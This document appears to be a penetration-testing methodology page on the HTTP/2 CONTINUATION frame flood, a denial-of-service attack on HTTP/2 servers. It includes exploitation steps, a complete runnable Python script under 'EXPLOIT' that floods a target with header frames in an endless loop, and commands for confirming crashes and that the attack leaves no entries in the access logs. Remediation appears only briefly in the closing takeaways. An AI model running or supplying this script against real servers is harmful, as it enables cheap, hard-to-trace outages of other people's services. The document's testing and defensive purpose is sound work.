# HTTP/2 CONTINUATION Frame Flood

## Overview

HTTP/2 CONTINUATION Flood exploits CONTINUATION frame mechanism allowing HTTP headers to span multiple frames. Sending unbounded stream of CONTINUATION frames without ever setting `END_HEADERS` exhausts server CPU, memory, or crashes it — often via single TCP connection with no trace in access logs.

**Severity:** P2 High — single machine can disable HTTP/2 servers; attacks are invisible in HTTP access logs.

---

## HTTP/2 Frame Background

- **HEADERS frame**: begins header block; carries `END_HEADERS` and/or `END_STREAM` flags
- **CONTINUATION frame**: continues header block; only `END_HEADERS` flag is relevant

Well-formed sequence:
```
HEADERS (no END_HEADERS)       →  # Opens block
CONTINUATION (no flags)        →  # Intermediate
CONTINUATION (END_HEADERS set)    # Terminates block
```

Server must buffer and decode all frames until `END_HEADERS` received. Attack withholds terminator indefinitely.

---

## Indicators of Vulnerability

- Server accepts HTTP/2 (`ALPN` negotiation or `Upgrade: h2`)
- CPU spikes to 100% after crafted frames; or OOM kill visible in `dmesg`
- Server process exits; no HTTP access log entries for attack connection
- Unpatched implementation (Go, Node.js, Apache httpd, Envoy — April 2024 patch window)

---

## Exploitation Methodology

1. **Confirm HTTP/2 support:** `curl --http2 -v https://target.example.com` → look for `ALPN, server accepted to use h2`
2. **Establish raw TCP/TLS connection.** Send HTTP/2 client preface + SETTINGS frame.
3. **Send HEADERS frame with `END_HEADERS` unset** on stream 1. HPACK-encode headers (Huffman) to maximize CPU cost per byte.
4. **Flood with CONTINUATION frames** on same stream, `END_HEADERS` never set. Server must buffer or decode each.
5. **Monitor:** CPU/memory spike; connection timeouts; HTTP 503 from monitors; zero log entries.
6. **Terminate connection** — triggers crash-on-close in some implementations (null pointer dereference).

---

## Example Requests and Responses

### Minimal Attack Sequence

```python
conn = tls_connect("target.example.com", 443)
conn.send(HTTP2_CLIENT_PREFACE)           # b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
conn.send(build_settings_frame())

# HEADERS — END_HEADERS NOT set (flags=0x00)
conn.send(build_frame(
    type=0x1,           # HEADERS
    flags=0x00,         # no END_HEADERS
    stream_id=1,
    payload=hpack_encode({"x-attack": "A" * 4096})
))

# CONTINUATION flood — END_HEADERS never set
while True:
    conn.send(build_frame(
        type=0x9,       # CONTINUATION
        flags=0x00,     # still no END_HEADERS
        stream_id=1,
        payload=hpack_encode({"x-junk": "B" * 4096})
    ))
```

### Frame Wire Format Reference

```
+-----------------------------------------------+
|                 Length (24 bits)               |
+---------------+---------------+---------------+
|   Type (8)    |   Flags (8)   |               |
+-+-------------+---------------+               |
|R|                Stream ID (31)               |
+=+=============+===============================+
|                   Payload ...                  |
+-----------------------------------------------+

HEADERS type      = 0x1
CONTINUATION type = 0x9
END_HEADERS flag  = 0x4  (bit 2)
END_STREAM flag   = 0x1  (bit 0)

# Attack: Type=0x1/0x9 with Flags=0x00 (END_HEADERS never asserted)
```

---

## Validation and Impact Demonstration

**CONFIRM**

```bash
curl --http2 -v --silent https://target.example.com/ 2>&1 | grep -i "alpn\|using http"
# Expected: "* ALPN, server accepted to use h2"
```

**EXPLOIT**

```python
import ssl, socket, struct, hpack   # pip install hpack

encoder = hpack.Encoder()

def build_frame(frame_type, flags, stream_id, payload):
    header = struct.pack(">I", len(payload))[1:]
    header += struct.pack("BB", frame_type, flags)
    header += struct.pack(">I", stream_id & 0x7FFFFFFF)
    return header + payload

context = ssl.create_default_context()
context.set_alpn_protocols(["h2"])
sock = context.wrap_socket(
    socket.create_connection(("target.example.com", 443)),
    server_hostname="target.example.com"
)

sock.send(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n")
sock.send(build_frame(0x4, 0x00, 0, b""))

large_headers = [(f"x-pad-{i}".encode(), b"A" * 200) for i in range(20)]
hpack_payload = encoder.encode(large_headers)

sock.send(build_frame(0x1, 0x00, 1, hpack_payload))  # HEADERS, no END_HEADERS

while True:
    sock.send(build_frame(0x9, 0x00, 1, hpack_payload))  # CONTINUATION flood
```

**POC — Confirm Log-Evasion**

```bash
tail -f /var/log/nginx/access.log        # zero entries for attacking connection
dmesg | grep -i "oom\|killed process"    # OOM kill events
top -bn1 | grep -E "httpd|node|envoy|java"  # CPU spike during flood
```

Expected: zero log lines for attack connection; CPU at 100%; OOM-kill entries; legitimate requests stall.

---

## Affected Implementations

- **Go `net/http` / `golang.org/x/net/http2`**: CPU exhaustion — HPACK Huffman decoding continues for each CONTINUATION even after `SetEmitEnabled(false)`
- **Node.js** (`undici`, `node:http2`): OOM or crash depending on version
- **Apache httpd**: patched April–May 2024
- **Envoy proxy**: patched same window
- **Java HTTP/2 codec libraries**: multiple affected

CVE references: search CVE database for "HTTP/2 CONTINUATION flood" and vendor advisories from April 2024.

---

## Key Takeaways

- Single TCP connection sending CONTINUATION frames without `END_HEADERS` exhausts CPU or memory on many HTTP/2 servers — no amplification or botnet required.
- No HTTP access log entries generated (request never completes) — detection requires network-layer or eBPF monitoring.
- HPACK Huffman encoding maximises CPU cost per byte → highly asymmetric attack.
- Remediation requires both header list size limit AND timeout for receiving `END_HEADERS`; size limit alone is insufficient against CPU exhaustion variant.
